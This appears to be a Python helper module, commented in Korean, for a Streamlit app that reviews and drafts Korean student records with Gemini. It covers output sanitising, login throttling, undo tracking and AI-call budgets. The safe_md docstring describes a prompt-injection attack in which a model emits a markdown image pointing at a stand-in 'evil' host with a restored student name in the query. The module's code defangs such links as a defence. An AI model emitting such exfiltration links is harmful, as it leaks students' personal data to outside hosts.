# -*- coding: utf-8 -*-
"""app.py 전용 순수 도우미 (Streamlit 비의존 — 단위 테스트 가능).

- 화면 라벨 상수(모드 라디오 등) — 앱과 AppTest가 함께 쓴다.
- safe_md: 모델 출력(마스킹 복원 후)을 st.markdown 계열로 보일 때 이미지·링크·URL·HTML을 무력화.
- apply_proofread_items: 오탈자 교정을 '원문에서 한 곳으로 특정되는 경우'에만 1회 반영.
- LoginLimiter / GlobalFailureCounter: 접근 암호 실패 지연·잠금.
- undo_context: 되돌리기 스택이 다른 학생/입력으로 새지 않게 입력 서명으로 묶는다.
- CallMeter / BatchControl / wrap_ai: 세션 AI 호출 상한, 일괄 작업 조기 중단, 세션 모델 주입.
"""

from __future__ import annotations

import functools
import hashlib
import re
import threading
import time
from collections import deque

from core.undo import has_undo, undo_stack_key

# ──────────────────────────────────────────────
# 화면 라벨 (테스트와 공유)
# ──────────────────────────────────────────────
MODE_KEY = "mode"
MODE_REVIEW = "🔍 기재 금지 표현 검토"
MODE_DRAFT = "✍️ 초안 쓰기 (세특·창체·행특)"
MODE_GUIDE = "📖 사용 안내"
MODE_OPTIONS = (MODE_REVIEW, MODE_DRAFT, MODE_GUIDE)

DRAFT_EDIT_LABEL = "초안 — 여기서 고친 내용이 점검·다운로드에 반영됩니다"
REVISED_EDIT_LABEL = "수정본 — 여기서 고친 내용이 점검·다운로드에 반영됩니다"

EMPTY_FILE_ERROR = "빈 파일"
AUTH_SETUP_ERROR = "관리자 설정 필요"


# ──────────────────────────────────────────────
# 서명(해시)
# ──────────────────────────────────────────────
def _feed(h, part) -> None:
    if part is None:
        h.update(b"\x00N")
    elif isinstance(part, bytes):
        h.update(b"\x00B" + len(part).to_bytes(8, "big") + part)
    elif isinstance(part, str):
        b = part.encode("utf-8", "surrogatepass")
        h.update(b"\x00S" + len(b).to_bytes(8, "big") + b)
    elif isinstance(part, (list, tuple)):
        h.update(b"\x00L" + len(part).to_bytes(8, "big"))
        for p in part:
            _feed(h, p)
    elif isinstance(part, dict):
        h.update(b"\x00D" + len(part).to_bytes(8, "big"))
        for k in sorted(part, key=str):
            _feed(h, str(k))
            _feed(h, part[k])
    elif isinstance(part, (set, frozenset)):
        _feed(h, sorted(str(x) for x in part))
    else:
        _feed(h, repr(part))


def text_sig(*parts) -> str:
    """문자열·목록·튜플·dict를 길이 접두 방식으로 이어 SHA-256 hex로 만든다(경계 충돌 없음)."""
    h = hashlib.sha256()
    for p in parts:
        _feed(h, p)
    return h.hexdigest()


# ──────────────────────────────────────────────
# 모델 출력 마크다운 무력화
# ──────────────────────────────────────────────
_SCHEME_RE = re.compile(r"(?i)\b([a-z][a-z0-9+.\-]{1,15})\s*:\s*//")
_DANGER_SCHEME_RE = re.compile(r"(?i)\b(javascript|data|vbscript|file|blob)\s*:")
_WWW_RE = re.compile(r"(?i)\bwww\.")
_MD_ESCAPE_RE = re.compile(r"([\\`*_{}\[\]()#+!|<>~$:])")
_MD_MIN_ESCAPE_RE = re.compile(r"([\\\[\]<>$])")


def _defang_urls(s: str) -> str:
    s = _SCHEME_RE.sub(lambda m: f"{m.group(1)}[:]//", s)
    s = _DANGER_SCHEME_RE.sub(lambda m: f"{m.group(1)}[:]", s)
    return _WWW_RE.sub(lambda m: m.group(0)[:3] + "[.]", s)


def safe_md(text) -> str:
    """모델이 만든 문구를 st.markdown/caption/warning 등에 안전하게 넣는다.

    프롬프트 주입으로 '![x](https://evil/?n=<복원된 이름>)' 같은 이미지·링크가 들어와도
    브라우저가 외부로 요청하지 않도록 URL을 무력화(https[:]//)하고 마크다운·HTML 기호를
    모두 백슬래시 이스케이프한다(보이는 글자는 그대로).
    """
    s = _defang_urls(str("" if text is None else text))
    return _MD_ESCAPE_RE.sub(r"\\\1", s)


def defang_md(text) -> str:
    """굵게(**) 등 서식은 살리고 이미지·링크·URL·HTML·수식만 무력화한다(규칙 경고문 등)."""
    s = _defang_urls(str("" if text is None else text))
    return _MD_MIN_ESCAPE_RE.sub(r"\\\1", s)


# ──────────────────────────────────────────────
# 입력 길이 상한
# ──────────────────────────────────────────────
def cap_text(text, limit: int) -> tuple[str, bool]:
    """limit자를 넘으면 잘라 (본문, 잘림 여부)를 돌려준다."""
    s = "" if text is None else str(text)
    if limit and len(s) > limit:
        return s[:limit], True
    return s, False


# ──────────────────────────────────────────────
# 오탈자 교정 반영 (문맥 기반 단일 치환)
# ──────────────────────────────────────────────
def apply_proofread_items(text: str, items: list[dict]) -> dict:
    """교정 항목을 원문에 '한 곳으로 특정될 때만' 1회씩 반영한다.

    - 항목에 context(앞뒤 단어를 포함한 원문 구절)가 있고 그 구절이 본문에 한 번만 나오면
      그 구절 안의 wrong만 바꾼다.
    - 아니면 wrong이 본문에 정확히 한 번 나올 때만 바꾼다.
    - 두 번 이상이면 어느 곳인지 모호하므로 건너뛰고(ambiguous), 없으면 missing.
    반환: {text, applied, ambiguous, missing}
    """
    out = text or ""
    applied: list[dict] = []
    ambiguous: list[dict] = []
    missing: list[dict] = []
    for it in items or []:
        wrong = str(it.get("wrong") or "")
        correct = str(it.get("correct") or "")
        if not wrong or wrong == correct:
            continue
        ctx = str(it.get("context") or "")
        if ctx and wrong in ctx and out.count(ctx) == 1:
            out = out.replace(ctx, ctx.replace(wrong, correct, 1), 1)
            applied.append(it)
            continue
        n = out.count(wrong)
        if n == 1:
            out = out.replace(wrong, correct, 1)
            applied.append(it)
        elif n == 0:
            missing.append(it)
        else:
            ambiguous.append(it)
    return {"text": out, "applied": applied, "ambiguous": ambiguous, "missing": missing}


# ──────────────────────────────────────────────
# 접근 암호 실패 제한
# ──────────────────────────────────────────────
class LoginLimiter:
    """세션별 실패 횟수에 따라 지수 지연(상한 max_delay)과 잠금(max_fails회 → lockout_s초)."""

    def __init__(
        self,
        max_fails: int = 8,
        lockout_s: float = 300.0,
        base_delay: float = 0.5,
        max_delay: float = 10.0,
        clock=time.time,
    ):
        self.max_fails = max_fails
        self.lockout_s = lockout_s
        self.base_delay = base_delay
        self.max_delay = max_delay
        self.clock = clock

    def locked_for(self, state: dict) -> float:
        """잠금 남은 초(0이면 시도 가능). 잠금이 끝나면 실패 횟수를 초기화한다."""
        until = float(state.get("locked_until") or 0)
        if not until:
            return 0.0
        rem = until - self.clock()
        if rem <= 0:
            state["locked_until"] = 0
            state["fails"] = 0
            return 0.0
        return rem

    def delay_for(self, state: dict) -> float:
        n = int(state.get("fails") or 0)
        if n <= 0:
            return 0.0
        return min(self.base_delay * (2 ** (n - 1)), self.max_delay)

    def record_failure(self, state: dict) -> None:
        state["fails"] = int(state.get("fails") or 0) + 1
        if state["fails"] >= self.max_fails:
            state["locked_until"] = self.clock() + self.lockout_s

    def record_success(self, state: dict) -> None:
        state["fails"] = 0
        state["locked_until"] = 0


class GlobalFailureCounter:
    """프로세스 전체 실패 급증 감지: window_s 안 실패가 threshold 이상이면 모든 시도를 늦춘다.

    개인정보는 담지 않는다(실패 시각만).
    """

    def __init__(
        self,
        window_s: float = 60.0,
        threshold: int = 20,
        step: float = 0.5,
        max_penalty: float = 5.0,
        clock=time.time,
    ):
        self.window_s = window_s
        self.threshold = threshold
        self.step = step
        self.max_penalty = max_penalty
        self.clock = clock
        self._lock = threading.Lock()
        self._times: deque = deque()

    def _trim(self, now: float) -> None:
        while self._times and now - self._times[0] > self.window_s:
            self._times.popleft()

    def record(self) -> None:
        with self._lock:
            now = self.clock()
            self._trim(now)
            self._times.append(now)
            # 메모리 상한
            while len(self._times) > 10_000:
                self._times.popleft()

    def recent(self) -> int:
        with self._lock:
            self._trim(self.clock())
            return len(self._times)

    def penalty(self) -> float:
        n = self.recent()
        if n < self.threshold:
            return 0.0
        return min((n - self.threshold + 1) * self.step, self.max_penalty)


# ──────────────────────────────────────────────
# 되돌리기 입력 서명
# ──────────────────────────────────────────────
UNDO_SIG_PREFIX = "__undo_sig__"


def undo_context(store, state_key: str, sig: str) -> bool:
    """state_key 되돌리기 스택이 sig(입력 서명)와 같은 맥락이면 True.

    다르면(다른 학생·새 입력) 스택을 비우고 새 서명을 기록한 뒤 False.
    """
    k = UNDO_SIG_PREFIX + state_key
    if store.get(k) == sig:
        return True
    store.pop(undo_stack_key(state_key), None)
    store[k] = sig
    return False


def clear_undo(store, *state_keys: str) -> None:
    """state_keys의 되돌리기 스택과 서명을 지운다."""
    for key in state_keys:
        store.pop(undo_stack_key(key), None)
        store.pop(UNDO_SIG_PREFIX + key, None)


def undo_visible(store, state_key: str, sig: str | None = None) -> bool:
    """되돌릴 값이 있고, sig가 주어지면 기록된 서명과 일치할 때만 True."""
    if not has_undo(store, state_key):
        return False
    if sig is None:
        return True
    stored = store.get(UNDO_SIG_PREFIX + state_key)
    return stored is None or stored == sig


# ──────────────────────────────────────────────
# AI 호출 상한 · 일괄 중단 · 세션 모델 주입
# ──────────────────────────────────────────────
AUTH_ERROR_RE = re.compile(
    r"\b40[13]\b|UNAUTHENTICATED|PERMISSION_DENIED|API[_ ]?KEY|INVALID_ARGUMENT.*key",
    re.IGNORECASE,
)
_RATE_MARKERS = ("429", "resource_exhausted", "resource exhausted", "rate limit", "quota")


class AiBudgetExceeded(RuntimeError):
    """세션 AI 호출 상한 초과."""


class BatchAborted(RuntimeError):
    """앞선 치명적 오류로 일괄 작업의 남은 호출을 건너뜀."""


def classify_ai_error(e: BaseException) -> str | None:
    """'credit' | 'auth' | 'rate' | 'budget' | None."""
    if isinstance(e, AiBudgetExceeded):
        return "budget"
    try:
        from core.gemini import GeminiCreditError

        if isinstance(e, GeminiCreditError):
            return "credit"
    except Exception:  # pragma: no cover
        pass
    msg = str(e)
    if AUTH_ERROR_RE.search(msg):
        return "auth"
    low = msg.lower()
    if any(m in low for m in _RATE_MARKERS):
        return "rate"
    return None


ABORT_REASONS = {
    "credit": "API 크레딧 소진·결제 문제",
    "auth": "API 키 인증 오류(401·403)",
    "rate": "요청 한도(429) 오류가 연속 발생",
    "budget": "이번 세션 AI 호출 한도 도달",
}


class CallMeter:
    """세션 AI 호출 수 계량(스레드 안전). cap을 넘으면 AiBudgetExceeded."""

    def __init__(self, cap: int = 500):
        self.cap = int(cap)
        self.n = 0
        self._lock = threading.Lock()

    def take(self, k: int = 1) -> None:
        with self._lock:
            if self.cap and self.n + k > self.cap:
                raise AiBudgetExceeded(
                    f"이번 세션의 AI 호출 한도({self.cap}회)에 도달했습니다. "
                    "결과를 내려받은 뒤 새 창에서 다시 시작하거나 관리자에게 문의하세요."
                )
            self.n += k

    def near_limit(self, ratio: float = 0.8) -> bool:
        return bool(self.cap) and self.n >= self.cap * ratio


class BatchControl:
    """일괄 작업 공유 중단 신호. 크레딧·인증·호출 한도 오류는 즉시, 429는 연속 N회에 중단."""

    def __init__(self, max_rate_streak: int = 5):
        self.event = threading.Event()
        self.reason = ""
        self.skipped = 0
        self.max_rate_streak = max_rate_streak
        self._streak = 0
        self._lock = threading.Lock()

    @property
    def aborted(self) -> bool:
        return self.event.is_set()

    def abort(self, reason: str) -> None:
        with self._lock:
            if not self.event.is_set():
                self.reason = reason
                self.event.set()

    def check(self) -> None:
        if self.event.is_set():
            with self._lock:
                self.skipped += 1
            raise BatchAborted(f"일괄 작업 중단 — {self.reason} (남은 항목은 호출하지 않음)")

    def note_error(self, e: BaseException) -> None:
        if isinstance(e, BatchAborted):
            return
        kind = classify_ai_error(e)
        if kind in ("credit", "auth", "budget"):
            self.abort(ABORT_REASONS[kind])
        elif kind == "rate":
            with self._lock:
                self._streak += 1
                hit = self._streak >= self.max_rate_streak
            if hit:
                self.abort(ABORT_REASONS["rate"])

    def note_ok(self) -> None:
        with self._lock:
            self._streak = 0


def wrap_ai(fn, *, meter=None, model_getter=None, batch_getter=None):
    """core.gemini 공개 함수를 감싼다: 일괄 중단 확인 → 호출 수 계량 → model= 주입 → 오류 분류.

    model_getter()가 값을 주고 호출부가 model=을 주지 않았으면 세션 모델을 넣는다
    (프로세스 전역 set_active_model에 기대지 않음).
    """

    @functools.wraps(fn)
    def call(*args, **kwargs):
        ctl = batch_getter() if batch_getter else None
        if ctl is not None:
            ctl.check()
        if model_getter is not None and "model" not in kwargs:
            m = model_getter()
            if m:
                kwargs["model"] = m
        try:
            if meter is not None:
                meter.take()
            out = fn(*args, **kwargs)
        except BaseException as e:
            if ctl is not None:
                ctl.note_error(e)
            raise
        if ctl is not None:
            ctl.note_ok()
        return out

    call.__wrapped_ai__ = True
    return call


# ──────────────────────────────────────────────
# 일괄 작업 도우미 (실패 재시도 · 요약표 · 필터)
# ──────────────────────────────────────────────
BATCH_FILTER_ALL = "전체"
BATCH_FILTER_PROBLEM = "문제만"
BATCH_FILTER_OVER = "분량 초과"
BATCH_FILTER_MODES = (BATCH_FILTER_ALL, BATCH_FILTER_PROBLEM, BATCH_FILTER_OVER)


def _is_failed(r) -> bool:
    if r is None or isinstance(r, BaseException):
        return True
    if isinstance(r, dict):
        return bool(r.get("error"))
    return False


def failed_indices(results) -> list[int]:
    """실패한 항목 번호 목록. None·예외 객체·error 값이 있는 dict를 실패로 본다."""
    return [i for i, r in enumerate(results or []) if _is_failed(r)]


def merge_retry_results(results, idx_to_result: dict) -> list:
    """재시도 결과({번호: 결과})를 원래 순서 목록에 끼워 넣은 새 목록 (입력은 바꾸지 않음).

    범위를 벗어난 번호는 무시한다.
    """
    out = list(results or [])
    for i, r in (idx_to_result or {}).items():
        try:
            k = int(i)
        except (TypeError, ValueError):
            continue
        if 0 <= k < len(out):
            out[k] = r
    return out


def _quality_avg(q) -> float | None:
    """core.gemini.quality_avg와 같은 계산(1~5 점수 평균) — gemini 모듈을 불러오지 않는다."""
    if not isinstance(q, dict):
        return None
    vals = []
    for s in q.get("scores", []) or []:
        v = s.get("score") if isinstance(s, dict) else None
        try:
            v = float(v)
        except (TypeError, ValueError):
            continue
        if v != v:  # NaN
            continue
        vals.append(min(5.0, max(1.0, v)))
    return sum(vals) / len(vals) if vals else None


def batch_summary_rows(batch, limit_chars: int, use_bytes: bool = False) -> list[dict]:
    """일괄 결과 목록 → 요약표 행 [{name, length, over_limit, risk_count, quality, proofread_count, error}].

    - 분량 본문: revised → draft → text 순으로 처음 있는 값(내보내기와 같은 본문).
    - length: use_bytes면 NEIS 바이트, 아니면 글자 수. 한도는 limit_chars(바이트면 ×3), 0이면 한도 없음.
    - risk_count: findings 수(없으면 0). quality: 품질 평균(1~5, 소수 첫째 자리) 또는 None.
    - proofread_count: 오탈자 수(검사 안 했으면 None). error: 실패 사유(없으면 '').
    """
    from core.rules import neis_bytes

    lim = int(limit_chars or 0)
    cap = lim * 3 if use_bytes else lim
    rows: list[dict] = []
    for b in batch or []:
        b = b if isinstance(b, dict) else {}
        body = b.get("revised") or b.get("draft") or b.get("text") or ""
        length = neis_bytes(body) if use_bytes else len(body)
        q = _quality_avg(b.get("quality"))
        pr = b.get("proofread")
        rows.append(
            {
                "name": str(b.get("name") or ""),
                "length": length,
                "over_limit": bool(cap) and length > cap,
                "risk_count": len(b.get("findings") or []),
                "quality": round(q, 1) if q is not None else None,
                "proofread_count": len(pr) if isinstance(pr, (list, tuple)) else None,
                "error": str(b.get("error") or ""),
            }
        )
    return rows


def filter_batch_rows(rows, mode: str) -> list[dict]:
    """요약표 행 필터: '전체' | '문제만'(실패·분량 초과·검출·오탈자 있음) | '분량 초과'. 모르는 값은 전체."""
    rows = list(rows or [])
    if mode == BATCH_FILTER_OVER:
        return [r for r in rows if r.get("over_limit")]
    if mode == BATCH_FILTER_PROBLEM:
        return [
            r
            for r in rows
            if r.get("error")
            or r.get("over_limit")
            or (r.get("risk_count") or 0) > 0
            or (r.get("proofread_count") or 0) > 0
        ]
    return rows
